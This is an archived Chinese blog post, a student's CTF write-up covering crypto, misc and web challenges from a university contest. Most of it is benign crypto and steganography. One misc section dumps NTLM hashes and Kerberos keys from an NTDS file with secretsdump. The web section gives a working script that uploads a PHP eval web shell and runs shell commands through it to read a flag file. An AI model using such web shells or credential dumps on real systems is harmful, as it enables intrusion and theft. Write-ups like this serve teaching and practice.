---
title: ZJUT2026CTF校赛WP
author: Tianz
blog_name: Tianz's Blog
blog_url: https://gendo.dpdns.org/
source_url: https://gendo.dpdns.org/ZJUT2026CTF%E6%A0%A1%E8%B5%9B
published_at: '2026-01-04'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
summary: 大一第三,被巨佬吓哭,本来打算打一半划水的,也划不了了(哭),两天赛程和榜一大哥都只打了一天. CryptoBasebase 64解码 1echo "VGhlIFNjaG9vbCBvZiBDb21wdXRlciBTY2llbmNlIGFuZCBUZWNobm9sb2d5IGF0IFpoZWppYW5nIFVuaXZlc...
license: 版权归原作者所有
content_hash: sha256:82eb6284f6d8e3cdbe43757be082a4d7964577953d8bf1afbd9640e63ea69864
---

> **原文标题**：ZJUT2026CTF校赛WP
> **作者 / 博客**：Tianz（[Tianz's Blog](https://gendo.dpdns.org/)）
> **原文链接**：<https://gendo.dpdns.org/ZJUT2026CTF%E6%A0%A1%E8%B5%9B>
> **发布日期**：2026-01-04 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![成绩](./images/01.webp)

大一第三,被巨佬吓哭,本来打算打一半划水的,也划不了了(哭),两天赛程和榜一大哥都只打了一天.

# Crypto

## Base

base 64解码

```bash
echo "VGhlIFNjaG9vbCBvZiBDb21wdXRlciBTY2llbmNlIGFuZCBUZWNobm9sb2d5IGF0IFpoZWppYW5nIFVuaXZlcnNpdHkgb2YgVGVjaG5vbG9neSBpcyBvbmUgb2YgdGhlIGxhcmdlc3QgYW5kIG1vc3QgZHluYW1pYyBjb2xsZWdlcyBpbiBaaGVqaWFuZyBVbml2ZXJzaXR5IG9mIFRlY2hub2xvZ3kuIFRoZSBjb2xsZWdlIGhhcyBhYm91dCAxOTAgZmFjdWx0eSBtZW1iZXJzIGFuZCBvdmVyIDMwMDAgc3R1ZGVudHMsIGluY2x1ZGluZyBtb3JlIHRoYW4gMTAwMCBncmFkdWF0ZSBzdHVkZW50cy4gSXRzIGNvbXB1dGVyIHNjaWVuY2UgYW5kIHRlY2hub2xvZ3kgZGlzY2lwbGluZSBpcyBhIGZpcnN0LWNsYXNzIGRpc2NpcGxpbmUgKENsYXNzIEEpIGluIFpoZWppYW5nIFByb3ZpbmNlLCBhbmQgaXQgaGFzIGEgZG9jdG9yYWwgZGVncmVlIHByb2dyYW0gaW4gYSBmaXJzdC1jbGFzcyBkaXNjaXBsaW5lLiBUaGUgY29sbGVnZSBoYXMgNSB1bmRlcmdyYWR1YXRlIG1ham9ycyBpbmNsdWRpbmcgQ29tcHV0ZXIgU2NpZW5jZSBhbmQgVGVjaG5vbG9neSwgU29mdHdhcmUgRW5naW5lZXJpbmcsIGFtb25nIHdoaWNoIDQgYXJlIG5hdGlvbmFsIGZpcnN0LWNsYXNzIHByb2Zlc3Npb25hbCBjb25zdHJ1Y3Rpb24gc2l0ZXMuIFRoZSBjb2xsZWdlIGFkaGVyZXMgdG8gdGhlIG1vdHRvIG9mICJzZWVraW5nIGlubm92YXRpb24gYW5kIGN1bHRpdmF0aW5nIHZpcnR1ZSIgYW5kIGhhcyBlc3RhYmxpc2hlZCB0YWxlbnQgY3VsdGl2YXRpb24gYW5kIHNjaWVudGlmaWMgcmVzZWFyY2ggY29vcGVyYXRpb24gcmVsYXRpb25zaGlwcyB3aXRoIG1hbnkgdW5pdmVyc2l0aWVzIGFuZCB3ZWxsLWtub3duIGVudGVycHJpc2VzIGF0IGhvbWUgYW5kIGFicm9hZC5UaGUgZmxhZyBpcyBTdGluZ2VyezM4NDctMTAyYS0zOTIxLTMyMzI5ODRiLTM5MTB9Lg==" | base64 -d
```

得到

```txt
The School of Computer Science and Technology at Zhejiang University of Technology is one of the largest and most dynamic colleges in Zhejiang University of Technology. The college has about 190 faculty members and over 3000 students, including more than 1000 graduate students. Its computer science and technology discipline is a first-class discipline (Class A) in Zhejiang Province, and it has a doctoral degree program in a first-class discipline. The college has 5 undergraduate majors including Computer Science and Technology, Software Engineering, among which 4 are national first-class professional construction sites. The college adheres to the motto of "seeking innovation and cultivating virtue" and has established talent cultivation and scientific research cooperation relationships with many universities and well-known enterprises at home and abroad.The flag is Stinger{3847-102a-3921-3232984b-3910}.
```

```
Stinger{3847-102a-3921-3232984b-3910}.
```

## LCM

RSA解码,(e * d) mod φ(n) = 1

```python
from Crypto.Util.number import inverse, long_to_bytes
c= 21836639223351646538673122270948754708632748984230121227325713886730629772535387822152484809704371606479180108788508278629775022347731395103611279028236762132409581324620400747946924016683019346561786994380816957538476468667674339206753606401839108019388515645196145761316687833715667550425664931802247583943402287831681789027479110705400233213825311630988519121779344981985638776069561402534163616757877168154334193662291703063953993297663739469957944847629561224875051730915614970141699235500017452221694887735504018584096736295218140044167516747836899477895668382681083286991571860315519566085143741085033773140491
n= 26484980038682142313793073386893368551367058505561550147035597071819538892989239539441467904648411706106690561653537388335958122918073207639835661875490000769165860731999478934233306302247843177190789035635749202107608257234527249556367324774117166264008297801416807211721986346080819293077777961226669273786317160193632902766183631707860423505387691514897753939732161030262636353267668729891659822523213252255209392072700932901825545433542772145384504976093694436403673192729663051943946795104405956716324627107076630474546417520154778603186571180107519319318100228575659406130637254026795963152055660586935921407437
gift= 13242490019341071156896536693446684275683529252780775073517798535909769446494619769720733952324205853053345280826768694167979061459036603819917830937745000384582930365999739467116653151123921588595394517817874601053804128617263624778183662387058583132004148900708403605860993173040409646538888980613334636892995714695656315036331838150268632076336147860652489874328510389422716992041124725824829104407103288074144045789148650639109469909054578290412166552498374688276402447037387835131268028597077802537733415180202021711496463550646939170072080033476577594014533462527182123170692520328063774061323473551026363646350
e = 65537
#私钥指数
d = inverse(e , gift)
flag = long_to_bytes(pow(c,d,n))
print(flag)
```

```
Stinger{0932-9321-9878-a3d3-321a932b}
```

## Affine

仿射密码$E(x) = ax + b \pmod m$
其中$gcd(a,m) = 1$
解密$D(x) = a^{-1} (x - b) \pmod m$

a,b可联立方程求解:

| 字符 | 十进制 | 密文(hex) | 密文(十进制) |
| --- | --- | --- | --- |
| S | 83 | d8 | 216 |
| t | 116 | 9f | 159 |

$83a + b \equiv 216 \pmod{256}$

$116a + b \equiv 159 \pmod{256}$

相减$33a \equiv 199 \pmod{256}$

$a \equiv 199 * 33^{-1} \pmod{256} \equiv 231 \pmod{256}$
反解b = 243

```python
cipher_hex = "d89fb235e416d1f0f862112a8ef84311628ef8622a118ef82a116243f82a118ef86243dfbe"
cipher = bytes.fromhex(cipher_hex)

a = 231
b = 243
mod = 256

plain = bytes((pow(a, -1, mod) * (c - b)) % mod for c in cipher)
print(plain)
```

```
Stinger{3921-3029-3912-31290312-3904}
```

## Keystroke

键盘坐标
2-2,1-5,1-8,3-6,2-5,1-3,1-4,3-1,2-7,1-7,1-5,3-3,1-5,2-4,1-5,1-3,2-1,3-7
stingerzjutctfteam

```
Stinger{3291-9584-fa31-fa932091-31228721}
```

## AES

提示:
密钥： Stinger123456789
向量： 1234567890abcdef
方法： AES
模式： CBC
加密输出文件： cipher_AES
直接解码:

```bash
K=$(echo -n 'Stinger123456789' | xxd -p)
IV=$(echo -n '1234567890abcdef' | xxd -p)
openssl enc -aes-128-cbc -d -in /mnt/d/ctf/2025ZJUT_noob/cipher_AES -out /mnt/d/ctf/2025ZJUT_noob/plain.bin -K $K -iv $IV
```

看文件头发现是压缩包

```
Stinger{4432-3212-9133-3a2f92c3-1921}
```

## feistel

feistel cipher
$\begin{cases}
L_{i+1} = R_i \
R_{i+1} = L_i \oplus F(R_i, K_i)
\end{cases}$
按题目反着来就行

```python
from Crypto.Util.Padding import pad,unpad
from Crypto.Util.number import bytes_to_long,long_to_bytes

MASK = 0xFFFFFFFFFFFFFFFF

def key_expansion(k, rounds):
    return [(k >> (i * 8)) & 0xFF for i in range(rounds)]

def round_function(r, k):
    r = (r ^ k) & MASK
    r = (r * 0xDEEDBEED) & MASK
    return r ^ (r >> 64)

def feistel_decrypt(cipher, key, rounds=8):
    # 加密最后输出 (right << 64) | left,相当于交换了 left 和 right
    right = cipher >> 64
    left = cipher & MASK
    left, right = right, left

    keys = key_expansion(key, rounds)

    # 反向执行轮函数
    for i in reversed(range(rounds)):
        # 加密: new_right = left ^ round_function(right, keys[i])
        #       left = right, right = new_right
        # 解密就是反向
        left, right = right, left ^ round_function(right, keys[i])

    # 匹配加密时的格式
    return (right << 64) | left

ciphertext = int("4D4ADCAB0F06DB32175BC65ECFDEE182", 16)
padkey = bytes_to_long(pad(b'Stinger',8,style='pkcs7'))

pt = feistel_decrypt(ciphertext, padkey)
plaintext = unpad(long_to_bytes(pt, 16), 16)

print(plaintext)
```

```
Stinger{2025}
```

## p4

不知道为什么flag直接给出了了…

```
Stinger{3923-2948-3921}
```

正常求解是Coppersmith 攻击
参考[博客](https://www.ruanx.net/coppersmith/)
使用sage中的small_roots

```
n = Integer(24361277624679961997376659914576135110586783592451685097986434706962679935107109176373414219022915440110889931179784800365562193064749560709644690632128115047057193809920954857816555555581842926628529734297644378493536642550217212633238675646080573579008268159015662964105883115256794218723395747970097323965474748506557969921440835421479547526494634661463648897428897023372597798965569966943065868512182070034686163802987825241871933636863308119466715685786545460427847501227524891488537044472217802376701791361284002429479413389183542352602967926348149357948479830428125682772469974711982362943705980558295147491453)

c = Integer(18576372223855378341903468575464615071629408335603284696042917703024390196146254088209749389713652851047848067332798170781818699631574286265989519467445753727312629596181638653297066607912570187855135911731467993242997716388752762856556510357924010506194024256698476268673590318787930611164217401319311875615129298908088427546895330236018800628197302176787735461003821740266171015914047666429308453209085102158153801510386354894793626349675294359611453354339077778852161496429512908579239860165509378057464434210069842449766369830660029534301196218659027769344969901159745638711401713631407407452737983918699562179245)

p4 = Integer(0xf6661b60eeacb833d4ada7fb24c602bf16518f8399da846edd43903a3522351dc966f73698f39f54e421d0e8bbc71fb07c09e716d054838ae6667e80c010d9e78dc8ccb3ef89d74e79373d388ed76841b75f432da96ea3922d06c2ddbe60a25d)

pbits = 1024
kbits = pbits - p4.nbits()
p4 = p4 << kbits

PR.<x> = PolynomialRing(Zmod(n))
f = x + p4

roots = f.small_roots(X=2^kbits, beta=0.4)

if roots:
    p = p4 + Integer(roots[0])
    print("p found")

q = n // p
phi = (p - 1) * (q - 1)
d = inverse_mod(65537, phi)

m = power_mod(c, d, n)
print(m.to_bytes())
```

## wienerattack

Wiener 定理指出：
$d < \frac{1}{3} n^{1/4}$
那么可以通过连分数展开$e/n$在多项式时间内恢复$d$
对$e/n$做连分数展开
枚举每个收敛分数$k/d’$
检查是否满足$ed’ \equiv 1 \pmod{k}$

```
e= 37207584427491382221091559255497342584720370636336268568126706752635080354217380934429812068196812323296420645816703304725435679215587524286436518519800071835160319413871347749836377095234181794345243705120759161023090920065912260277038313055272485675009322584499585869480960896241096816086387424138043673761
n= 54339894654521228845201845129116846843883056137773532798744590271489431881285260036460357872621320283345826708996939533114729149444148049845727019171117384367977236053656282561441392311898416774719041121404686991564019419832503524174804026277760139486362420048961877430850924324841249426267570510561403339827
c= 51604097386483617488739333830846191335961420313329376068202588256048552938827600805598872957368765022901397767196926542431956292174814378046286899974508171806785889540889691386306524461224460110711875517249642573741563804947954891895513474502051902827040236550447384314233193989312716666041889139704535815308

for conv in continued_fraction(e/n).convergents():
    k = conv.numerator()
    d = conv.denominator()
    if k == 0:
        continue
    if (e*d - 1) % k != 0:
        continue
    phi = (e*d - 1) // k
    s = n - phi + 1
    discr = s*s - 4*n
    if discr >= 0 and is_square(discr):
        m = pow(c, d, n).lift()
        flag = int(m).to_bytes((m.nbits() + 7) // 8, 'big')
        print(flag)
        break
```

```
Stinger{0932-9321-9878-a3d3-321a932b}
```

## far_or_near

提示z3求解器

```python
from z3 import *

cipher_hex = "36113334383a2d143a1c0a3035452905191a041106301b4e4e4d48552e"
cipher = bytes.fromhex(cipher_hex)

# 创建 Z3 求解器
solver = Solver()

# 创建 29 个字节变量表示 flag
flag = [BitVec(f'flag_{i}', 8) for i in range(29)]

# 约束1:ASCII
for i in range(29):
    solver.add(flag[i] >= 32)
    solver.add(flag[i] <= 126)

# 约束2:前缀 "Stinger{"
known_prefix = b"Stinger{"
for i in range(len(known_prefix)):
    solver.add(flag[i] == known_prefix[i])

# 约束3: 后缀 "}"
solver.add(flag[28] == ord('}'))

# 约束4: 加密算法约束
distances = [Int(f'dist_{i}') for i in range(29)]
solver.add(distances[0] == 10)  # 初始 distance

# distance
for i in range(1, 29):
    solver.add(distances[i] == If((flag[i-1] & 1) == 0, distances[i-1] + 1, distances[i-1] - 1))

# 加密约束
for i in range(29):
    # if i + distances[i] < 28: target = i + distances[i]
    # else: target = distances[i]
    target = If(i + distances[i] < 28, i + distances[i], distances[i])

    # 约束: cipher[i] = flag[i] ^ flag[target]
    constraint = False
    for possible_target in range(29):
        condition = (target == possible_target)
        result = (cipher[i] == (flag[i] ^ flag[possible_target]))
        constraint = Or(constraint, And(condition, result))

    solver.add(constraint)

if solver.check() == sat:
    model = solver.model()
    result = bytes([model[flag[i]].as_long() for i in range(29)])
    print(f"解: {result}")
```

```
Stinger{Use_Z3_solver_tool!!}
```

## notcoprime

$p = ae + 1, q = be + 1$
即 $e | (p-1) 且 e | (q-1)$
因此在模 p 和模 q 的乘法群中存在阶为 e 的元素
$c \equiv m^e \pmod n$,e与 $\varphi(n)$不互质,$x$ -> $x^e$ 在 $Z_n^*$ 上不是双射,可枚举的多个 e 次根.
用CRT合并解

```
from Crypto.Util.number import *
p= 29751261192896832026565030149269313202972170714822798881261217988594807031448278351974722075525254828748249975560009319098565542350123382823590995012503069
q= 19763530347557043028049532996545242999161043463670112195919856058234973115901263997701221843554957688064431035726049096614220927000439655975959742787424227
e= 167
c= 69996841784396992872602482296915867307352974181239649891978951698675333074143697677096390539736669329465979054262263743844182672159210118642878320028143008891343725492184988586211167846742603830736058861221150516962092721992039616072074294142394651600518734760655100494106587310779076778984430676290951102239
R.<x> = Zmod(p)[]
f = x ^ e - c
cp = f.roots()
R.<x> = Zmod(q)[]
f = x ^ e - c
cq = f.roots()
#CRT
for i in cp:
    for j in cq:
        m =crt([int(i[0]),int(j[0])],[p,q])
        flag = long_to_bytes(m)
        if b'Stinger' in flag:
            print(flag)
```

```
Stinger{3712-9921-3912-98ab-33120421}
```

## ManyTimePad

和上面的z3差不多

```python
import string
with open('cipher', 'rb') as f:
    cipher = f.read()

KEY_LEN = 38
num_blocks = len(cipher) // KEY_LEN

# 将密文分块
blocks = [cipher[i*KEY_LEN:(i+1)*KEY_LEN] for i in range(num_blocks)]

key = bytearray(KEY_LEN)

printable = set(string.printable.encode('ascii'))

for j in range(KEY_LEN):
    # 每一列
    col_cipher = [b[j] for b in blocks]

    candidates = []

    # 爆破该位置的密钥字节 k
    for k in range(256):
        decrypted_chars = [c ^ k for c in col_cipher]

        # 检查是否所有解密字符都在可打印范围内
        if all(chr(c) in string.printable for c in decrypted_chars):
            score = 0
            for c in decrypted_chars:
                ch = chr(c)
                if ch in string.ascii_letters or ch == ' ':
                    score += 1
            candidates.append((score, k))

    # 选择分数最高的候选者
    candidates.sort(key=lambda x: x[0], reverse=True)

    if candidates:
        key[j] = candidates[0][1]
    else:
        key[j] = 0

print(f"Flag: {key.decode()}")
```

```
Stinger{Many_time_pad_is_not_safe_!!!}
```

# Misc

## zip1

```powershell
7z l flag.zip
```

得到

```txt
Type = zip
Physical Size = 226
Comment = 密码：aV8xT3YzX0N0Zg==
```

base64解码

```bash
echo "aV8xT3YzX0N0Zg==" | base64 -d
```

得到`i_1Ov3_Ctf`,使用密码解压得到flag文件

```
flag{c71f0a9b-1e9b-4bd7-a1d2-93afc8120c91}
```

## 相机的秘密

是图片,使用StegSolve

```cmd
java -jar StegSolve-1.5-alpha1.jar
```

发现EXIF信息

```txt
Comment data
Length: 1b (27)
Dump of data:
Hex: 001b666c61677b45 7869665f496e666f 5f49735f55736566 756c7d
Ascii: ..flag{E xif_Info _Is_Usef ul}
```

```
flag{Exif_Info_Is_Useful}
```

## zip2

伪加密
修改中央目录的+08偏移

```txt
50 4B 01 02 14 00 14 00 09 00
```

到

```txt
50 4B 01 02 14 00 14 00 00 00
```

有一个压缩包和图片,继续使用StegSolve
LSB隐写

```txt
password 1sCTF666
```

最神人的是password是`password1sCTF666`

```
flag{f92bd1cc2a5e44289cf99a3d6e755bc2}
```

## zip3

zip套娃

```python
import zipfile
import os
zip_file = "100.zip"
password = "nestedpassword-0.02508752348381546"

def extract_nested_zip(zip_file, password):
    while True:
        try:
            with zipfile.ZipFile(zip_file) as zf:
                zf.extractall(pwd=password.encode())
                next_zip = None
                next_pass_file = None
                for f in files:
                    if f.endswith('.zip'):
                        next_zip = f
                    if f.endswith('.txt'):
                        next_pass_file = f

                if not next_zip:
                    print("end")
                    break

                if next_pass_file:
                    with open(next_pass_file, 'r') as f:
                        password = f.read().strip()

                zip_file = next_zip

        except Exception as e:
            print(f"Error: {e}")
            break

extract_nested_zip(zip_file,password)
```

```
CTF{n3stEd_zIp_fIlE_is_s0_3a8y}
```

## 域控密码读取

改的第八届浙江省赛Simple_Domain的题,改的很烂
使用Impacket

```bash
python secretsdump.py -ntds NTDS -system SYSTEM LOCAL
```

```
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0xae5564d04e225ccba0d2643161c48b10
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: ddb6a826834aad5816b4c80b5220276b
[*] Reading and decrypting hashes from NTDS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
vagrant:1000:aad3b435b51404eeaad3b435b51404ee:e02bc503339d51f71d913c245d35b50b:::
WINTERFELL$:1001:aad3b435b51404eeaad3b435b51404ee:aa685d65871bfdf122009745b03f8e01:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:8bf38852ab8d3a887ae867500c9a48c5:::
CASTELBLACK$:1104:aad3b435b51404eeaad3b435b51404ee:723026eda8195b4bd9e82caef809c40f:::
arya.stark:1109:aad3b435b51404eeaad3b435b51404ee:4f622f4cd4284a887228940e2ff4e709:::
eddard.stark:1110:aad3b435b51404eeaad3b435b51404ee:d977b98c6c9282c5c478be1d97b237b8:::
catelyn.stark:1111:aad3b435b51404eeaad3b435b51404ee:cba36eccfd9d949c73bc73715364aff5:::
robb.stark:1112:aad3b435b51404eeaad3b435b51404ee:831486ac7f26860c9e2f51ac91e1a07a:::
sansa.stark:1113:aad3b435b51404eeaad3b435b51404ee:2c643546d00054420505a2bf86d77c47:::
brandon.stark:1114:aad3b435b51404eeaad3b435b51404ee:84bbaa1c58b7f69d2192560a3f932129:::
rickon.stark:1115:aad3b435b51404eeaad3b435b51404ee:7978dc8a66d8e480d9a86041f8409560:::
hodor:1116:aad3b435b51404eeaad3b435b51404ee:337d2667505c203904bd899c6c95525e:::
jon.snow:1117:aad3b435b51404eeaad3b435b51404ee:b8d76e56e9dac90539aff05e3ccb1755:::
samwell.tarly:1118:aad3b435b51404eeaad3b435b51404ee:f5db9e027ef824d029262068ac826843:::
jeor.mormont:1119:aad3b435b51404eeaad3b435b51404ee:6dccf1c567c56a40e56691a723a49664:::
sql_svc:1120:aad3b435b51404eeaad3b435b51404ee:84a5092f53390ea48d660be52b93b804:::
SEVENKINGDOMS$:1121:aad3b435b51404eeaad3b435b51404ee:1b89cf55c349b296a8fc34f95d7580e0:::
[*] Kerberos keys from NTDS
Administrator:aes256-cts-hmac-sha1-96:e7aa0f8a649aa96fab5ed9e65438392bfc549cb2695ac4237e97996823619972
Administrator:aes128-cts-hmac-sha1-96:bb7b6aed58a7a395e0e674ac76c28aa0
Administrator:des-cbc-md5:fe58cdcd13a43243
vagrant:aes256-cts-hmac-sha1-96:aa97635c942315178db04791ffa240411c36963b5a5e775e785c6bd21dd11c24
vagrant:aes128-cts-hmac-sha1-96:0d7c6160ffb016857b9af96c44110ab1
vagrant:des-cbc-md5:16dc9e8ad3dfc47f
WINTERFELL$:aes256-cts-hmac-sha1-96:c0880c4af7d14d09402a8138bb48d1b526e1fa5f5fc4ce4f9fe89ef2422eb304
WINTERFELL$:aes128-cts-hmac-sha1-96:23b19c152d6b8c3aa275b16b082675ed
WINTERFELL$:des-cbc-md5:7ff72c75d5d683b5
krbtgt:aes256-cts-hmac-sha1-96:82b8cbbbe398df35611657a4fab06f32fedc6a9c0036ae6e0988193de5c30a8c
krbtgt:aes128-cts-hmac-sha1-96:d4a753716a2747b19c1eb09a9e0d4a97
krbtgt:des-cbc-md5:708ad92523fdf7b6
CASTELBLACK$:aes256-cts-hmac-sha1-96:ac20a1c7051889152b6811094c6e52bd854d347a0e9b52ad63b6ea98794b1423
CASTELBLACK$:aes128-cts-hmac-sha1-96:c1fe9a27470b9bd8e0e9537e4f63b3ae
CASTELBLACK$:des-cbc-md5:fec498bf3eea5ef8
arya.stark:aes256-cts-hmac-sha1-96:2001e8fb3da02f3be6945b4cce16e6abdd304974615d6feca7d135d4009d4f7d
arya.stark:aes128-cts-hmac-sha1-96:8477cba28e7d7cfe5338d172a23d74df
arya.stark:des-cbc-md5:13525243d6643285
eddard.stark:aes256-cts-hmac-sha1-96:f6b4d01107eb34c0ecb5f07d804fa9959dce6643f8e4688df17623b847ec7fc4
eddard.stark:aes128-cts-hmac-sha1-96:5f9b06a24b90862367ec221a11f92203
eddard.stark:des-cbc-md5:8067f7abecc7d346
catelyn.stark:aes256-cts-hmac-sha1-96:c8302e270b04252251de40b2bd5fba37395b55d5ed9ac95e03213dc739827283
catelyn.stark:aes128-cts-hmac-sha1-96:50ce7e2ad069fa40fb2bc7f5f9643d93
catelyn.stark:des-cbc-md5:6b314670a2f84cfb
robb.stark:aes256-cts-hmac-sha1-96:d7df5069178bbc93fdc34bbbcb8e374fd75c44d6ce51000f24688925cc4d9c2a
robb.stark:aes128-cts-hmac-sha1-96:b2965905e68356d63fedd9904357cc42
robb.stark:des-cbc-md5:c4b62c797f5dd01f
sansa.stark:aes256-cts-hmac-sha1-96:cd2460a78e8993442498d3f242a88ae110ec6556e40c8add6aab12cfb44b3fa1
sansa.stark:aes128-cts-hmac-sha1-96:18b9d10bd18d1956ba73c14426ec519f
sansa.stark:des-cbc-md5:e66445757c31c176
brandon.stark:aes256-cts-hmac-sha1-96:6dd181186b68898376d3236662f8aeb8fa68e4b5880744034d293d18b6753b10
brandon.stark:aes128-cts-hmac-sha1-96:9de3581a163bd056073b71ab23142d73
brandon.stark:des-cbc-md5:76e61fda8a4f5245
rickon.stark:aes256-cts-hmac-sha1-96:79ffda34e5b23584b3bd67c887629815bb9ab8a1952ae9fda15511996587dcda
rickon.stark:aes128-cts-hmac-sha1-96:d4a0669b1eff6caa42f2632ebca8cd8d
rickon.stark:des-cbc-md5:b9ec3b8f2fd9d98a
hodor:aes256-cts-hmac-sha1-96:a33579ec769f3d6477a98e72102a7f8964f09a745c1191a705d8e1c3ab6e4287
hodor:aes128-cts-hmac-sha1-96:929126dcca8c698230b5787e8f5a5b60
hodor:des-cbc-md5:d5764373f2545dfd
jon.snow:aes256-cts-hmac-sha1-96:5a1bc13364e758131f87a1f37d2f1b1fa8aa7a4be10e3fe5a69e80a5c4c408fb
jon.snow:aes128-cts-hmac-sha1-96:d8bc99ccfebe2d6e97d15f147aa50e8b
jon.snow:des-cbc-md5:084358ceb3290d7c
samwell.tarly:aes256-cts-hmac-sha1-96:b66738c4d2391b0602871d0a5cd1f9add8ff6b91dcbb7bc325dc76986496c605
samwell.tarly:aes128-cts-hmac-sha1-96:3943b4ac630b0294d5a4e8b940101fae
samwell.tarly:des-cbc-md5:5efed0e0a45dd951
jeor.mormont:aes256-cts-hmac-sha1-96:be10f893afa35457fcf61ecc40dc032399b7aee77c87bb71dd2fe91411d2bd50
jeor.mormont:aes128-cts-hmac-sha1-96:1b0a98958e19d6092c8e8dc1d25c788b
jeor.mormont:des-cbc-md5:1a68641a3e9bb6ea
sql_svc:aes256-cts-hmac-sha1-96:24d57467625d5510d6acfddf776264db60a40c934fcf518eacd7916936b1d6af
sql_svc:aes128-cts-hmac-sha1-96:01290f5b76c04e39fb2cb58330a22029
sql_svc:des-cbc-md5:8645d5cd402f16c7
SEVENKINGDOMS$:aes256-cts-hmac-sha1-96:c2ac7ab055d49ba523564eab3bfe041e026ce6745413cb8ea19514771de06080
SEVENKINGDOMS$:aes128-cts-hmac-sha1-96:5796cbf539ac141f8fed3a05892eff12
SEVENKINGDOMS$:des-cbc-md5:92d5bf79fe57158a
[*] Cleaning up...
```

压缩包注释

```txt
密码为11位，是解密脚本的名称，不需要添加前缀和后缀
```

```
secretsdump
```

解压发现是改为txt的zip
注释

```txt
压缩密码是和管理员有关的32位字符
```

枚举和管理员有关的字符,结果是

```
aad3b435b51404eeaad3b435b51404ee
```

拿空 LM Hash的值作密码,无语了
[sheep的愤怒](https://blog.fridayssheep.top/archives/zjut_2026_ctf_review)

```
CTF{aad3b435b51404eeaad3b435b51404ee}
```

## 都是你的戳 (未解出)

挺有意思的
给了一张图

```bash
binwalk challenge.jpg
```

```
DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             PNG image, 2048 x 2048, 8-bit/color RGB, non-interlaced
223           0xDF            Zlib compressed data, default compression
4116349       0x3ECF7D        Zip archive data, at least v2.0 to extract, name: gallery/
4116387       0x3ECFA3        Zip archive data, at least v2.0 to extract, compressed size: 35704, uncompressed size: 35854, name: gallery/01.jpg
4152135       0x3F5B47        Zip archive data, at least v2.0 to extract, compressed size: 35704, uncompressed size: 35854, name: gallery/02.jpg
4187883       0x3FE6EB        Zip archive data, at least v2.0 to extract, compressed size: 35704, uncompressed size: 35854, name: gallery/03.jpg
4223631       0x40728F        Zip archive data, at least v2.0 to extract, compressed size: 35704, uncompressed size: 35854, name: gallery/04.jpg
4259379       0x40FE33        Zip archive data, at least v2.0 to extract, compressed size: 35704, uncompressed size: 35854, name: gallery/05.jpg
4295127       0x4189D7        Zip archive data, at least v2.0 to extract, compressed size: 35704, uncompressed size: 35854, name: gallery/06.jpg
4330875       0x42157B        Zip archive data, at least v2.0 to extract, compressed size: 35704, uncompressed size: 35854, name: gallery/07.jpg
4366623       0x42A11F        Zip archive data, at least v2.0 to extract, compressed size: 492, uncompressed size: 1867, name: secret_letter.txt
4368023       0x42A697        End of Zip archive, footer length: 22
```

发现末位有zip

```bash
binwalk -e challenge.jpg
```

在`./gallery`下

```bash
stat -c '%n %Y' *.jpg
```

查看时间戳

```
01.jpg 1710000084
02.jpg 1710000106
03.jpg 1710000110
04.jpg 1710000102
05.jpg 1710000076
06.jpg 1710000102
07.jpg 1710000122
```

一眼ASCII编码
解出`TimeKey`后就没招了.
知道歌词`secret_letter.txt`中有隐写,但是不知是什么隐写
赛后知道是空格和Tab的snow隐写

```bash
stegsnow -C -p TimeKey secret_letter.txt
```

```
flag{Time_Stamps_Are_Interesting}
```

# Web

## file_upload1

看控制台

```html
<input type="file" name="fileToUpload" id="fileToUpload" accept="image/jpeg,image/png,image/gif">
```

前端限制,写一个python脚本

```python
import requests
url = "http://ctf.zjutsoft.cn:10053/"

content = "<?php @eval($_POST['cmd']);?>"
filename = "shell.php"
files = {
    'fileToUpload': (filename, content, "image/jpeg")
}

data = {
    'submit': '上传文件'
}

try:
    response = requests.post(url, files=files, data=data)
    print(f"Status: {response.status_code}")
    print(f"Response: {response.text}")
except Exception as e:
    print(f"Error: {e}")
```

Status: 200,执行

```python
new_url = "http://ctf.zjutsoft.cn:10053/uploads/shell.php"
response_lst = requests.post(new_url , data={'cmd': "system('ls -la /');"})
print(response_lst.status_code)
print(response_lst.text)
```

```txt
200
total 88
drwxr-xr-x   1 root root 4096 Jan  6 19:37 .
drwxr-xr-x   1 root root 4096 Jan  6 19:37 ..
-rwxr-xr-x   1 root root    0 Jan  6 19:37 .dockerenv
drwxr-xr-x   1 root root 4096 Dec 12 20:36 bin
drwxr-xr-x   2 root root 4096 Sep  3  2022 boot
drwxr-xr-x   5 root root  340 Jan  6 19:37 dev
drwxr-xr-x   1 root root 4096 Jan  6 19:37 etc
-rw-r--r--   1 root root   43 Jan  6 19:37 flag.txt
drwxr-xr-x   2 root root 4096 Sep  3  2022 home
drwxr-xr-x   1 root root 4096 Nov 15  2022 lib
drwxr-xr-x   2 root root 4096 Nov 14  2022 lib64
drwxr-xr-x   2 root root 4096 Nov 14  2022 media
drwxr-xr-x   2 root root 4096 Nov 14  2022 mnt
drwxr-xr-x   2 root root 4096 Nov 14  2022 opt
dr-xr-xr-x 389 root root    0 Jan  6 19:37 proc
drwx------   1 root root 4096 Nov 15  2022 root
drwxr-xr-x   1 root root 4096 Nov 15  2022 run
drwxr-xr-x   1 root root 4096 Dec 12 20:36 sbin
drwxr-xr-x   2 root root 4096 Nov 14  2022 srv
dr-xr-xr-x  13 root root    0 Jan  6 19:37 sys
drwxrwxrwt   1 root root 4096 Jan  6 20:08 tmp
drwxr-xr-x   1 root root 4096 Nov 14  2022 usr
drwxr-xr-x   1 root root 4096 Nov 15  2022 var
```

发现`flag.txt`

```python
response_flag = requests.post(new_url , data={'cmd': "system('cat /flag.txt');"})
print(response_flag.status_code)
print(response_flag.text)
```

得到flag

```
flag{09937ba0-55ef-473e-bd15-4686b01e6530}
```

## 这是真的web签到题

F12

```javascript
(function(){

    document.oncontextmenu = () => false;

    console.log(
        "%cConsole is not only for errors.",
        "color:#ff4d4f;font-size:16px"
    );

})();

function _0x3f(a){
    return String.fromCharCode(a);
}

